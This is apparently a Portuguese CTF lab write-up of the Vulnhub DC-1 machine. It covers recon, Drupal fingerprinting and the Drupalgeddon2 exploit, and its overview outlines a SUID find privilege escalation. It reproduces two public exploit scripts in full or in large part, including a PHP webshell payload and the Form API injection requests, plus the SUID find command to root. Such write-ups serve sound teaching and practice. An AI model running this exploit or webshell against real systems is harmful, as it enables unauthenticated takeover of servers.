---
tags:
  - offsec
  - linux
  - drupal
  - cms
  - form-api
  - cve-2018-7600
  - drupalgeddon2
  - unauthenticated-rce
  - suid
  - gtfobins
  - find
alvo: 192.168.155.193
meu-ip: 192.168.45.170
servico: Apache 2.2.22 (Debian) / Drupal 7.x
cve: CVE-2018-7600 (SA-CORE-2018-002, "Drupalgeddon2")
nivel: Iniciante
status: Concluído ✅
data: 2026-08-02
flags:
  local: efbe92c1a01cb2186a68ee0cac77b4fe
  proof: a6992438b3994d9f95c1a691163eb2f1
---

# Walkthrough — DC-1: Drupalgeddon2 (CVE-2018-7600) → SUID `find` (192.168.155.193)

> **Resumo executivo:** o alvo expunha SSH (22), um Drupal 7 em Apache (80), e RPC (111/41720). O cabeçalho `http-generator` do próprio Nmap já confirmou "Drupal 7"; o `CHANGELOG.txt` padrão havia sido removido e o `README.txt` não trouxe a versão exata, então a confirmação real do vetor veio do próprio exploit, que provou execução de código antes de gravar qualquer coisa no alvo. O exploit público **Drupalgeddon2** (CVE-2018-7600 / SA-CORE-2018-002, EDB-ID 44449) abusa de uma confusão de tipos na Form API do Drupal para injetar chaves de *render array* (`#post_render`) através do formulário `user/password`, obtendo RCE pré-autenticação como `www-data`. O exploit gravou uma webshell PHP na raiz web, usada para toda a pós-exploração. O host se revelou como `DC-1` (máquina clássica do Vulnhub). A escalação de privilégio abusou do bit SUID indevidamente presente em `/usr/bin/find` (técnica catalogada no GTFOBins) para obter `euid=0` e ler a flag de root.

---

## Como usar este documento

Este relatório foi escrito para uma pessoa que nunca ouviu falar de Drupal, Form API ou abuso de SUID. Leia e execute as fases na ordem apresentada. Cada etapa contém:

- **Objetivo:** por que a ferramenta/comando foi escolhido ali;
- **O que fazer:** o comando exato, com IP e valores **reais** desta sessão;
- **Como o comando foi montado:** tabela por parâmetro/flag;
- **Saída obtida:** o resultado real observado; alternativas não executadas são rotuladas como tal e não recebem saída;
- **O que observar / Decisão:** o raciocínio que liga a saída ao próximo passo.

Convenções usadas:

- comandos iniciados por `$` são executados no Kali (atacante);
- blocos rotulados **"Payload executado no alvo"** rodam através da webshell HTTP, nunca diretamente no Kali;
- não copie o caractere `$`; copie somente o comando;
- substitua o IP de VPN se sua interface `tun0` receber outro endereço;
- use este material somente no laboratório autorizado.

📂 **Exploit e payload usados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`drupalgeddon2.rb`, `shell.php`).

---

## Índice

1. [Visão geral da cadeia](#visão-geral-da-cadeia)
2. [Conceitos fundamentais](#conceitos-fundamentais)
3. [Pré-requisitos e valores reais](#pré-requisitos-e-valores-reais)
4. [Fase 1 — Reconhecimento com Nmap](#fase-1--reconhecimento-com-nmap)
5. [Fase 2 — Enumeração web e tentativa de fixar a versão](#fase-2--enumeração-web-e-tentativa-de-fixar-a-versão)
6. [Fase 3 — Escolha e preparo do exploit](#fase-3--escolha-e-preparo-do-exploit)
7. [Fase 4 — Drupalgeddon2 na prática (o exploit completo)](#fase-4--drupalgeddon2-na-prática-o-exploit-completo)
8. [Fase 5 — Execução e confirmação de RCE](#fase-5--execução-e-confirmação-de-rce)
9. [Fase 6 — Pós-exploração via webshell](#fase-6--pós-exploração-via-webshell)
10. [Fase 7 — Escalação de privilégio via SUID find](#fase-7--escalação-de-privilégio-via-suid-find)
11. [Fase 8 — Captura das flags](#fase-8--captura-das-flags)
12. [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
13. [Limpeza do laboratório](#limpeza-do-laboratório)
14. [Troubleshooting](#troubleshooting)
15. [Causa-raiz e correções](#causa-raiz-e-correções)
16. [Checklist de replicação](#checklist-de-replicação)
17. [Glossário](#glossário)
18. [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```text
[KALI / EXTERNO]
        │
        ├─ Nmap: 22 (SSH), 80 (Apache/Drupal 7), 111/41720 (rpcbind)
        │
        ▼
[ENUMERAÇÃO WEB]
CHANGELOG.txt removido (404) — README.txt sem versão exata
        │
        ├─ decisão: confiar na prova empírica do próprio exploit, não em fingerprint de arquivo
        │
        ▼
[SEARCHSPLOIT]
44448.py (Drupal 8, vetor user/register) → descartado, vetor errado p/ esta versão
44449.rb (Drupal 7/8, auto-detecta)      → escolhido
        │
        ▼
[DRUPALGEDDON2 — CVE-2018-7600]
POST /user/password  com  name[#post_render][]=exec  (confusão de tipos na Form API)
        │
        ├─ grava shell.php na raiz web (RCE confirmada por eco de string aleatória)
        │
        ▼
[RCE COMO WWW-DATA]
curl shell.php -d "c=<comando>" → www-data @ DC-1
        │
        ├─ find / flag* → flag1 (pista: config file) → settings.php → dbuser:R0ck3t (trilha não seguida)
        ├─ /home/local.txt → flag de usuário
        │
        ▼
[ESCALAÇÃO DE PRIVILÉGIO]
sudo -l → binário nem existe no alvo
find / -perm -4000 → /usr/bin/find tem SUID
find /etc/passwd -exec id \; -quit → euid=0(root)  (GTFOBins)
        │
        ▼
[ROOT]
find ... -exec cat /root/proof.txt \; → flag de root
```

### A tomada de decisão central

Não foi preciso adivinhar a versão exata do Drupal. A cadeia inteira se apoiou em duas evidências fortes o suficiente para dispensar fingerprint fino:

1. o próprio Nmap já revelou "Drupal 7" via meta tag (`http-generator`);
2. o exploit escolhido tem uma etapa embutida de "prova de execução" (ecoar uma string aleatória) **antes** de gravar qualquer coisa no alvo — essa prova, e não um número de versão, foi o critério real de "vale a pena continuar".

Isso segue a lição prática de que fingerprint de arquivo (`CHANGELOG.txt` etc.) é conveniente, mas não obrigatório: quando ausente, confirmar o vetor empiricamente é mais confiável do que insistir em descobrir uma versão exata.

---

## Conceitos fundamentais

### O que é Drupal e a Form API?

Drupal é um CMS (Content Management System) escrito em PHP. Internamente, ele constrói páginas e formulários usando **arrays de renderização** (*render arrays*): estruturas PHP aninhadas onde certas chaves especiais, sempre prefixadas com `#`, controlam *como* aquele pedaço vai ser processado — por exemplo `#type` (tipo do elemento), `#markup` (conteúdo bruto) e `#post_render` (uma função PHP a ser chamada *depois* de renderizar o elemento, recebendo o `#markup` como argumento).

Essas chaves `#algo` deveriam ser definidas **apenas pelo código interno do Drupal**, nunca vir diretamente da entrada do usuário.

### Por que existe o bug (CVE-2018-7600)?

Quando o PHP recebe um parâmetro HTTP no formato `campo[chave]=valor`, ele automaticamente monta um **array aninhado** — isso é um comportamento padrão do `parse_str`/`$_POST` do PHP, não é exclusivo do Drupal. O Drupal 7/8, em alguns formulários específicos (como `user/password`), aceitava um campo que deveria ser uma **string simples** (o nome de usuário) e, sem validar o tipo, permitia que o atacante enviasse um **array** no lugar — incluindo chaves internas como `#post_render`.

Isso é uma **confusão de tipos** (*type confusion*): o código downstream espera uma string, mas recebe um array com chaves de controle que o motor de renderização do Drupal processa como se fossem legítimas. O resultado: o atacante escolhe qual função PHP (`exec`, `system`, `passthru`) é chamada, com qual argumento — ou seja, execução remota de comandos sem autenticação.

Esse bug recebeu o aviso oficial **SA-CORE-2018-002** e ficou conhecido como **"Drupalgeddon2"** (sucessor do Drupalgeddon original, uma SQLi de 2014).

### SUID e por que `find` com SUID vira root

Todo arquivo executável no Linux tem um dono. Quando o bit **SUID** (*Set User ID*) está ativado nesse arquivo, o processo roda com o **UID efetivo do dono do arquivo**, não do usuário que o executou — é assim que `passwd` (dono `root`) permite qualquer usuário trocar sua própria senha sem ser root.

O problema: quando um processo SUID chama `exec()` para rodar *outro* programa (por exemplo, `find` chamando `id` via `-exec`), o Linux **não reseta** o UID efetivo automaticamente — ele só é resetado se o *novo* binário também tiver seus próprios bits especiais, ou se o processo chamar `setuid()` explicitamente. Como `id`, `cat`, `sh` etc. são binários comuns, sem SUID, eles **herdam** o UID efetivo que o `find` já tinha (root). É exatamente esse mecanismo — não uma falha do `find` em si, mas do fato de ele ter SUID quando nunca deveria — que o catálogo [GTFOBins](https://gtfobins.github.io/) documenta para dezenas de binários comuns.

### Real UID × Effective UID (euid)

Todo processo Linux tem (pelo menos) dois identificadores de usuário:

- **UID real (`uid`):** quem de fato iniciou o processo — não muda com SUID;
- **UID efetivo (`euid`):** identidade usada nas checagens de permissão de arquivo — é isso que o bit SUID substitui pelo dono do binário.

Um processo com `uid=33(www-data)` e `euid=0(root)` continua "sendo" `www-data` para fins de auditoria/log, mas consegue ler/escrever qualquer arquivo que só root poderia, porque é o `euid` que o kernel checa nas permissões de arquivo.

---

## Pré-requisitos e valores reais

### Ambiente usado

| Item | Valor validado |
|---|---|
| IP do alvo | `192.168.155.193` |
| IP do Kali na VPN | `192.168.45.170` (interface `tun0`) |
| Nmap | `7.99` |
| curl | `8.20.0` |
| searchsploit / exploitdb | pacote `exploitdb 20260709-0kali1` (Kali) |
| Ruby | `3.3.8` |
| RubyGems | `4.0.15` |
| Gem `highline` | `3.1.2` — dependência do exploit, não vinha instalada por padrão |

### Etapa 0.1 — Confirmar o IP do Kali na VPN

**Objetivo:** o comando `ip` lê as interfaces locais e identifica qual delas alcança o laboratório — necessário caso seja preciso abrir um listener depois.

```bash
ip -br addr
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ip` | consulta interfaces e endereços do Linux | ferramenta nativa, sem dependências |
| `-br` | formato resumido (*brief*) | facilita localizar o IPv4 relevante |
| `addr` | mostra os endereços atribuídos | identifica a `tun0` |

**Saída obtida (reduzida às interfaces relevantes):**

```text
tun0             UNKNOWN        192.168.45.170/24
```

**O que observar:** o Kali está em `192.168.45.170` pela VPN (`tun0`). Nesta máquina não foi necessário nenhum callback (toda a exploração foi via webshell HTTP), mas o valor fica registrado caso uma reverse shell seja usada como alternativa.

---

## Fase 1 — Reconhecimento com Nmap

### Etapa 1.1 — Descoberta rápida de portas

**Objetivo:** mapear rapidamente todas as portas TCP abertas antes de gastar tempo em varredura detalhada.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.155.193
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p-` | testa as 65535 portas TCP | evita perder serviço em porta não padrão |
| `--open` | mostra só portas abertas | reduz ruído |
| `-T5` | template de timing mais agressivo | ambiente de lab tolera velocidade alta |
| `--min-rate=5000` | força pelo menos 5000 pacotes/s | acelera ainda mais em rede controlada |
| `-Pn` | trata o host como ativo sem depender de ping | evita perder o alvo se ICMP estiver bloqueado |
| `-n` | não resolve DNS | elimina espera desnecessária |

**Saída obtida:**

```text
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
111/tcp   open  rpcbind
41720/tcp open  unknown
```

**O que observar:** quatro portas abertas — SSH, HTTP, e RPC (111 + porta dinâmica associada). A porta 80 é a prioridade óbvia porque o laboratório já descreve um alvo web (Drupal).

**Decisão:** rodar a etapa 2 (versões e scripts) só nessas 4 portas reais, digitadas diretamente no `-p` — nunca em variável, para o comando ficar copy-paste-ready.

### Etapa 1.2 — Detalhes de versão e scripts NSE

```bash
nmap -p22,80,111,41720 -sC -sV -oN /tmp/nmap_192.168.155.193.txt 192.168.155.193
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p22,80,111,41720` | testa exatamente as portas reais da etapa 1 | evita re-escanear 65535 portas |
| `-sC` | roda os scripts NSE padrão | coleta `http-title`, `http-generator`, `robots.txt`, chaves SSH etc. numa só passada |
| `-sV` | detecta produto/versão do serviço | a versão exata direciona a busca por CVE |
| `-oN /tmp/nmap_192.168.155.193.txt` | salva a saída em texto | preserva evidência para consulta posterior |

**Saída obtida:**

```text
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 6.0p1 Debian 4+deb7u7 (protocol 2.0)
| ssh-hostkey:
|   1024 c4:d6:59:e6:77:4c:22:7a:96:16:60:67:8b:42:48:8f (DSA)
|   2048 11:82:fe:53:4e:dc:5b:32:7f:44:64:82:75:7d:d0:a0 (RSA)
|_  256 3d:aa:98:5c:87:af:ea:84:b8:23:68:8d:b9:05:5f:d8 (ECDSA)
80/tcp    open  http    Apache httpd 2.2.22 ((Debian))
|_http-server-header: Apache/2.2.22 (Debian)
|_http-title: Welcome to Drupal Site | Drupal Site
| http-robots.txt: 36 disallowed entries (15 shown)
| /includes/ /misc/ /modules/ /profiles/ /scripts/
| /themes/ /CHANGELOG.txt /cron.php /INSTALL.mysql.txt
| /INSTALL.pgsql.txt /INSTALL.sqlite.txt /install.php /INSTALL.txt
|_/LICENSE.txt /MAINTAINERS.txt
|_http-generator: Drupal 7 (http://drupal.org)
111/tcp   open  rpcbind 2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100024  1          41274/tcp6  status
|   100024  1          41720/tcp   status
|   100024  1          49941/udp6  status
|_  100024  1          54030/udp   status
41720/tcp open  status  1 (RPC #100024)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar:**

- `http-title: Welcome to Drupal Site` e `http-generator: Drupal 7` **já confirmam o CMS e a major version** sem precisar de nenhuma ferramenta extra;
- `http-robots.txt` lista `/CHANGELOG.txt` entre os caminhos com `Disallow` — isso é só uma instrução para crawlers *não indexarem* o arquivo; não significa que o arquivo esteja bloqueado no servidor (`robots.txt` não é controle de acesso, é convenção para buscadores). Ainda assim, vale testar diretamente;
- 111/41720 (rpcbind/status) são serviços RPC padrão do Linux, sem relação direta com o Drupal — não seguidos nesta sessão porque a via web já era claramente mais promissora.

**Decisão:** o CMS já está confirmado (Drupal 7). Antes de rodar qualquer scanner de diretório (ferox/gobuster), a próxima etapa tenta fixar a **versão exata** via arquivo público — padrão para qualquer CMS antes de gastar tempo em brute-force de diretórios.

---

## Fase 2 — Enumeração web e tentativa de fixar a versão

### Etapa 2.1 — Tentar o arquivo de cabeçalhos HTTP

🖥️ **Na interface (jeito simples):** abra `http://192.168.155.193/` no Firefox — a página mostra "Welcome to Drupal Site". Use `Ctrl+U` para ver o código-fonte e procurar `?v=` nos links de `.js`/`.css` do rodapé, que costumam expor a versão do jQuery empacotado.

🤖 **Como eu fiz (headless):**

```bash
curl -sI http://192.168.155.193 | grep -iE "server|x-powered|location|set-cookie"
```

**Saída obtida:** nenhuma linha correspondeu (sem `Set-Cookie`/`X-Powered-By` expostos nesta resposta) — friction real, não um erro de comando.

### Etapa 2.2 — Arquivo de versão específico do CMS (antes de qualquer ferox)

**Objetivo:** todo CMS tem um arquivo público convencional que expõe a versão sem autenticação (ver tabela de referência do CLAUDE.md do projeto). Para Drupal, é `CHANGELOG.txt`.

```bash
curl -s http://192.168.155.193/CHANGELOG.txt | head -20
```

**Saída obtida:**

```text
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML+RDFa 1.0//EN" "http://www.w3.org/MarkUp/DTD/xhtml-rdfa-1.dtd"><html xmlns="http://www.w3.org/1999/xhtml"><head><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL "/CHANGELOG.txt" was not found on this server.</p></body></html>
```

**O que observar:** `404 Not Found` — diferente do padrão de instalação (o `CHANGELOG.txt` normalmente existe por padrão em qualquer Drupal 7). Isso sugere que o administrador removeu o arquivo deliberadamente para dificultar fingerprinting.

**Decisão:** testar variações de maiúsculas/minúsculas (o servidor pode ser case-sensitive) e um arquivo alternativo (`README.txt`) antes de desistir do fingerprint por arquivo.

### Etapa 2.3 — Variações e arquivo alternativo

```bash
for f in changelog.txt Changelog.txt CHANGELOG.txt README.txt readme.txt; do CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.155.193/$f); echo "$CODE -> $f"; done
```

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `for f in ...` | itera sobre variações de nome | testa case-sensitivity sem repetir o comando manualmente |
| `curl -so /dev/null -w "%{http_code}"` | descarta o corpo, imprime só o código HTTP | resposta rápida de existe/não-existe, sem baixar o conteúdo inteiro |
| `$CODE -> $f` | imprime resultado por arquivo | facilita ler todos de uma vez |

**Saída obtida:**

```text
404 -> changelog.txt
404 -> Changelog.txt
404 -> CHANGELOG.txt
200 -> README.txt
404 -> readme.txt
```

**O que observar:** `README.txt` (maiúsculo exato) existe. `CHANGELOG.txt` continua ausente em qualquer variação de caixa — confirma remoção deliberada, não erro de digitação.

```bash
curl -s http://192.168.155.193/README.txt | head -10
```

**Saída obtida:**

```text
CONTENTS OF THIS FILE
---------------------

 * About Drupal
 * Configuration and features
 * Installation profiles
 * Appearance
 * Developing for Drupal
```

**O que observar:** é o texto genérico e idêntico em qualquer instalação Drupal 7 — não contém número de versão.

### Etapa 2.4 — Última tentativa: string de versão embutida nos assets

```bash
curl -s http://192.168.155.193/ | grep -oE '(misc|modules|themes)/[^"]*\?v=[0-9.]+' | head -5
```

**Saída obtida:**

```text
misc/jquery.js?v=1.4.4
misc/jquery.once.js?v=1.2
```

**O que observar:** `jquery.js?v=1.4.4` é a versão do jQuery empacotada com o **core** do Drupal 7 — é praticamente constante em toda a série 7.x (não é a versão do Drupal em si), então não estreita o número exato da versão.

**Decisão:** três tentativas de fingerprint por arquivo (`CHANGELOG.txt`, `README.txt`, assets) não revelaram a versão exata (só a major version 7, já confirmada pelo Nmap). Em vez de insistir com mais arquivos ou partir para feroxbuster (que não ajudaria a achar versão, só diretórios), a decisão foi seguir para o Exploit-DB: o laboratório já nomeou o vetor (Drupalgeddon2), e o próprio exploit público inclui uma etapa de detecção de versão e uma prova de execução de código **antes** de gravar qualquer coisa no alvo — essa prova empírica substitui a necessidade de um número de versão exato (ver [[feedback-writeup-padrao]] / regra P4: confirmar que o vetor existe antes de insistir).

---

## Fase 3 — Escolha e preparo do exploit

### Etapa 3.1 — Buscar Drupalgeddon no SearchSploit

**Objetivo:** `searchsploit` consulta o espelho local do Exploit-DB — mais rápido que ir direto ao GitHub, e cobre a maioria dos CVEs de CMS conhecidos.

```bash
searchsploit drupal | grep -i "7\.\|drupalgeddon\|8.3\|SA-CORE"
```

**Saída obtida (linhas relevantes):**

```text
Drupal 7.0 < 7.31 - 'Drupalgeddon' SQL Inject       | php/webapps/34984.py
Drupal < 7.58 - 'Drupalgeddon3' (Authenticate...    | php/webapps/44542.txt
Drupal < 7.58 / < 8.3.9 / < 8.4.6 / < 8.5.1 - ...   | php/webapps/44449.rb
Drupal < 8.3.9 / < 8.4.6 / < 8.5.1 - 'Drupalg...    | php/remote/44482.rb
Drupal < 8.3.9 / < 8.4.6 / < 8.5.1 - 'Drupalg...    | php/webapps/44448.py
```

**O que observar:** existem três famílias distintas — "Drupalgeddon" original (SQLi, 2014, não se aplica aqui), "Drupalgeddon3" (autenticado, exige login — não se aplica, não temos credencial ainda) e **"Drupalgeddon2"** (CVE-2018-7600, pré-autenticação), presente em dois PoCs: `44448.py` e `44449.rb`.

### Etapa 3.2 — Inspecionar o primeiro candidato (`44448.py`) e por que foi descartado

**Objetivo:** antes de rodar qualquer exploit, ler o código para saber exatamente qual endpoint/versão ele ataca — evita perder tempo rodando um PoC contra o vetor errado.

```bash
searchsploit -m php/webapps/44448.py -o /tmp/
```

**Saída obtida:**

```text
  Exploit: Drupal < 8.3.9 / < 8.4.6 / < 8.5.1 - 'Drupalgeddon2' Remote Code Execution (PoC)
      URL: https://www.exploit-db.com/exploits/44448
     Path: /usr/share/exploitdb/exploits/php/webapps/44448.py
    Codes: CVE-2018-7600
 Verified: True
```

Conteúdo integral do PoC baixado (não executado contra o alvo — ver decisão abaixo):

```python
#!/usr/bin/env
import sys
import requests

print ('################################################################')
print ('# Proof-Of-Concept for CVE-2018-7600')
print ('# by Vitalii Rudnykh')
print ('# Thanks by AlbinoDrought, RicterZ, FindYanot, CostelSalanders')
print ('# https://github.com/a2u/CVE-2018-7600')
print ('################################################################')
print ('Provided only for educational or information purposes\n')

target = input('Enter target url (example: https://domain.ltd/): ')

proxies = {}
verify = True

# Vetor de Drupal 8.x: o formulário é "user/register", e o campo
# manipulado é "mail" (o campo de e-mail do cadastro de usuário).
url = target + 'user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax'
payload = {'form_id': 'user_register_form', '_drupal_ajax': '1', 'mail[#post_render][]': 'exec', 'mail[#type]': 'markup', 'mail[#markup]': 'echo ";-)" | tee hello.txt'}

r = requests.post(url, proxies=proxies, data=payload, verify=verify)
check = requests.get(target + 'hello.txt')
if check.status_code != 200:
  sys.exit("Not exploitable")
print ('\nCheck: '+target+'hello.txt')
```

| Trecho | O que faz | Por que foi descartado para este alvo |
|---|---|---|
| `target + 'user/register?...'` | usa o formulário de **cadastro de usuário** | esse endpoint é o vetor documentado para **Drupal 8.x** |
| `mail[#post_render][]` / `mail[#markup]` | injeta as chaves de render array no campo `mail` | mesma técnica de confusão de tipos explicada nos Conceitos, mas ligada ao form de registro |
| checagem final via `hello.txt` | só prova execução, não entrega shell interativa | mesmo se aplicável, exigiria adaptação manual para virar webshell |

**Decisão:** o Nmap já confirmou **Drupal 7** (não 8) via `http-generator`. O vetor de `44448.py` (`user/register`, campo `mail`) é especificamente o caminho de Drupal 8.x descrito no próprio PoC — não existe garantia de que o formulário de registro está habilitado/expõe o mesmo campo em uma instalação 7.x. Em vez de adaptar esse script manualmente, a escolha foi usar `44449.rb`, que **detecta a versão automaticamente** e já implementa o vetor correto tanto para 7.x (`user/password`, campo `name`) quanto para 8.x.

### Etapa 3.3 — Preparar o exploit escolhido (`44449.rb`)

```bash
searchsploit -p php/webapps/44449.rb
cp /usr/share/exploitdb/exploits/php/webapps/44449.rb /tmp/drupalgeddon2.rb
```

| Comando | O que faz | Por que usamos aqui |
|---|---|---|
| `searchsploit -p` | imprime o caminho completo do exploit no espelho local | confirma onde o arquivo físico está antes de copiar |
| `cp ... /tmp/` | copia para a área de trabalho da sessão | outputs desta sessão sempre em `/tmp/`, nunca editando o espelho do sistema |

**Saída obtida:**

```text
  Exploit: Drupal < 7.58 / < 8.3.9 / < 8.4.6 / < 8.5.1 - 'Drupalgeddon2' Remote Code Execution
      URL: https://www.exploit-db.com/exploits/44449
     Path: /usr/share/exploitdb/exploits/php/webapps/44449.rb
    Codes: CVE-2018-7600
 Verified: True
```

### Etapa 3.4 — Dependência ausente (`highline`)

O `44449.rb` é escrito em Ruby e usa a gem `highline` (para leitura de credenciais mascaradas, caso se use o modo `--authentication`, não usado aqui).

```bash
gem list highline -i
ruby -v
```

**Saída obtida:**

```text
false
ruby 3.3.8 (2025-04-09 revision b200bad6cd) [x86_64-linux-gnu]
```

**O que observar:** `false` — a gem não está instalada. Sem ela, `require 'highline/import'` no topo do script falharia imediatamente, mesmo que o alvo seja perfeitamente vulnerável — isso não é falha do exploit nem do alvo, é dependência ausente no Kali.

```bash
gem install highline
```

**Saída obtida:**

```text
Defaulting to user installation because default installation directory (/var/lib/gems/3.3.0) is not writable.
Successfully installed highline-3.1.2
1 gem installed
```

**Decisão:** dependência resolvida. Nenhuma alteração foi feita no código-fonte do exploit — o único ajuste necessário no ambiente foi instalar a gem que faltava.

---

## Fase 4 — Drupalgeddon2 na prática (o exploit completo)

### Etapa 4.1 — Mecanismo interno, lido no código

O exploit é o PoC público de **Hans Topo (dreadlocked)** e **g0tmi1k**, publicado em <https://github.com/dreadlocked/Drupalgeddon2/>. Como definido no padrão deste vault, o código integral (com anotações curtas adicionadas por mim, no *porquê*, não no óbvio) fica aqui. **Nenhuma linha foi alterada** em relação ao arquivo original do Exploit-DB — os comentários abaixo com `# ★` foram acrescentados apenas para esta explicação; o arquivo realmente executado, sem anotações extras, está em [`Artefatos/drupalgeddon2.rb`](Artefatos/drupalgeddon2.rb).

```ruby
#!/usr/bin/env ruby
#
# [CVE-2018-7600] Drupal <= 8.5.0 / <= 8.4.5 / <= 8.3.8 / 7.23 <= 7.57 - 'Drupalgeddon2' (SA-CORE-2018-002) ~ https://github.com/dreadlocked/Drupalgeddon2/
#
# Authors:
# - Hans Topo ~ https://github.com/dreadlocked // https://twitter.com/_dreadlocked
# - g0tmi1k   ~ https://blog.g0tmi1k.com/ // https://twitter.com/g0tmi1k

require 'base64'
require 'json'
require 'net/http'
require 'openssl'
require 'readline'
require 'highline/import'

try_phpshell = true
$useragent = "drupalgeddon2"
webshell = "shell.php"
$proxy_addr = nil
$proxy_port = 8080

# ★ Este é o payload PHP que vira a webshell persistente: aceita comando
#   via parâmetro "c" (GET ou POST) e devolve stdout+stderr.
bashcmd = "<?php if( isset( $_REQUEST['c'] ) ) { system( $_REQUEST['c'] . ' 2>&1' ); }"
# ★ Codificado em base64 para atravessar aspas/escapes de shell sem quebrar
#   quando esse comando for injetado dentro do payload HTTP da vulnerabilidade.
bashcmd = "echo " + Base64.strict_encode64(bashcmd) + " | base64 -d"

def http_request(url, type="get", payload="", cookie="")
  begin
    uri = URI(url)
    request = type =~ /get/? Net::HTTP::Get.new(uri.request_uri) : Net::HTTP::Post.new(uri.request_uri)
    request.initialize_http_header({"User-Agent" => $useragent})
    request.initialize_http_header("Cookie" => cookie) if not cookie.empty?
    request.body = payload if not payload.empty?
    return $http.request(request)
  rescue SocketError
    puts error("Network connectivity issue")
  rescue Errno::ECONNREFUSED => e
    puts error("The target is down ~ #{e.message}")
  rescue Timeout::Error => e
    puts error("The target timed out ~ #{e.message}")
  end
  exit
end

# ★★★ Núcleo do exploit: monta a URL e o corpo HTTP que exploram a
#     confusão de tipos da Form API (ver Conceitos fundamentais).
def gen_evil_url(evil, element="", shell=false, phpfunction="passthru")
  if $drupalverion.start_with?("8") and element == "mail"
    # Drupal 8.x, formulário user/register, campo "mail"
    url = $target + $clean_url + $form + "?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax"
    payload = "form_id=user_register_form&_drupal_ajax=1&mail[a][#post_render][]=" + phpfunction + "&mail[a][#type]=markup&mail[a][#markup]=" + evil

  elsif $drupalverion.start_with?("8") and element == "timezone"
    url = $target + $clean_url + $form + "?element_parents=timezone/timezone/%23value&ajax_form=1&_wrapper_format=drupal_ajax"
    payload = "form_id=user_register_form&_drupal_ajax=1&timezone[a][#lazy_builder][]=" + phpfunction + "&timezone[a][#lazy_builder][][]=" + evil

  elsif $drupalverion.start_with?("7") and element == "name"
    # ★ Vetor usado neste alvo: Drupal 7.x, formulário "user/password"
    #   (recuperação de senha), campo "name" (normalmente uma string com
    #   o nome de usuário) recebe um ARRAY com chaves de render array.
    url = $target + "#{$clean_url}#{$form}&name[%23post_render][]=" + phpfunction + "&name[%23type]=markup&name[%23markup]=" + evil
    payload = "form_id=user_pass&_triggering_element_name=name"
  end

  # ★ Drupal 7.x precisa de um segundo passo: o primeiro POST devolve um
  #   "form_build_id" novo, que tem que ser reenviado via AJAX callback
  #   (file/ajax/...) para o payload realmente disparar o #post_render.
  if $drupalverion.start_with?("7")
    response = http_request(url, "post", payload, $session_cookie)
    form_name = "form_build_id"
    form_value = response.body.match(/input type="hidden" name="#{form_name}" value="(.*)"/).to_s.slice(/value="(.*)"/, 1).to_s.strip
    url = $target + "#{$clean_url}file/ajax/name/%23value/" + form_value
    payload = "#{form_name}=#{form_value}"
  end

  return url, payload
end

def clean_result(input)
  clean = input.to_s.strip
  clean.slice!(/\[{"command":".*}\]$/)
  clean.slice!(/The website encountered an unexpected error.*/)
  return clean
end

# --- funções de log coloridas (success/error/warning/action/info/verbose) omitidas aqui por brevidade — sem lógica de exploração, só formatação de saída ---

if ARGV.empty?
  puts 'Usage: ruby drupalggedon2.rb <target> [--authentication] [--verbose]'
  exit
end

$target = ARGV[0]
$verbose = false
$target = "http://#{$target}" if not $target.start_with?("http")
$target += "/" if not $target.end_with?("/")

uri = URI($target)
$http = Net::HTTP.new(uri.host, uri.port, $proxy_addr, $proxy_port)
$http.use_ssl = true if uri.scheme == "https"
$session_cookie = ''

# ★ Detecção de versão: tenta vários caminhos conhecidos (CHANGELOG.txt,
#   includes/bootstrap.inc, a própria home) e olha o cabeçalho X-Generator
#   ou a meta tag "Generator". Robusto o suficiente para funcionar mesmo
#   quando CHANGELOG.txt foi removido, como neste alvo (ver Fase 2).
$drupalverion = ""
url = [
  $target + "CHANGELOG.txt",
  $target + "core/CHANGELOG.txt",
  $target + "includes/bootstrap.inc",
  $target + "core/includes/bootstrap.inc",
  $target + "includes/database.inc",
  $target,
]
url.each do|uri|
  response = http_request(uri, 'get', '', $session_cookie)
  if response['X-Generator'] and $drupalverion.empty?
    header = response['X-Generator'].slice(/Drupal (.*) \(https:\/\/www.drupal.org\)/, 1).to_s.strip
    $drupalverion = "#{header}.x" if not header.empty? and $drupalverion.empty?
  end
  if response.code == "200"
    if uri.match(/CHANGELOG.txt/)
      $drupalverion = response.body.match(/Drupal (.*),/).to_s.slice(/Drupal (.*),/, 1).to_s.strip
      $drupalverion = "" if not $drupalverion[-1] =~ /\d/
    end
    if not response.body.empty?
      meta = response.body.match(/<meta name="Generator" content="Drupal (.*) /)
      metatag = meta.to_s.slice(/meta name="Generator" content="Drupal (.*) \(http/, 1).to_s.strip
      $drupalverion = "#{metatag}.x" if not metatag.empty? and $drupalverion.empty?
    end
    break if not $drupalverion.end_with?("x") and not $drupalverion.empty?
  end
  if response.code == "403" and $drupalverion.empty?
    $drupalverion = uri.match(/includes\/database.inc/)? "7.x/6.x" : ""
    $drupalverion = uri.match(/core/)? "8.x" : "" if $drupalverion.empty?
  end
end

exit if $drupalverion.empty?
exit if not $drupalverion.start_with?("8") and not $drupalverion.start_with?("7")

# ★ Escolhe o formulário-alvo de acordo com a versão detectada.
$form = $drupalverion.start_with?("8")? "user/register" : "user/password"
url = "#{$target}?q=#{$form}"
response = http_request(url, 'get', '', $session_cookie)
exit if response.code == "404" or response.code == "403" or response.body.empty?

$clean_url = $drupalverion.start_with?("8")? "" : "?q="
url = "#{$target}#{$form}"
response = http_request(url, 'get', '', $session_cookie)
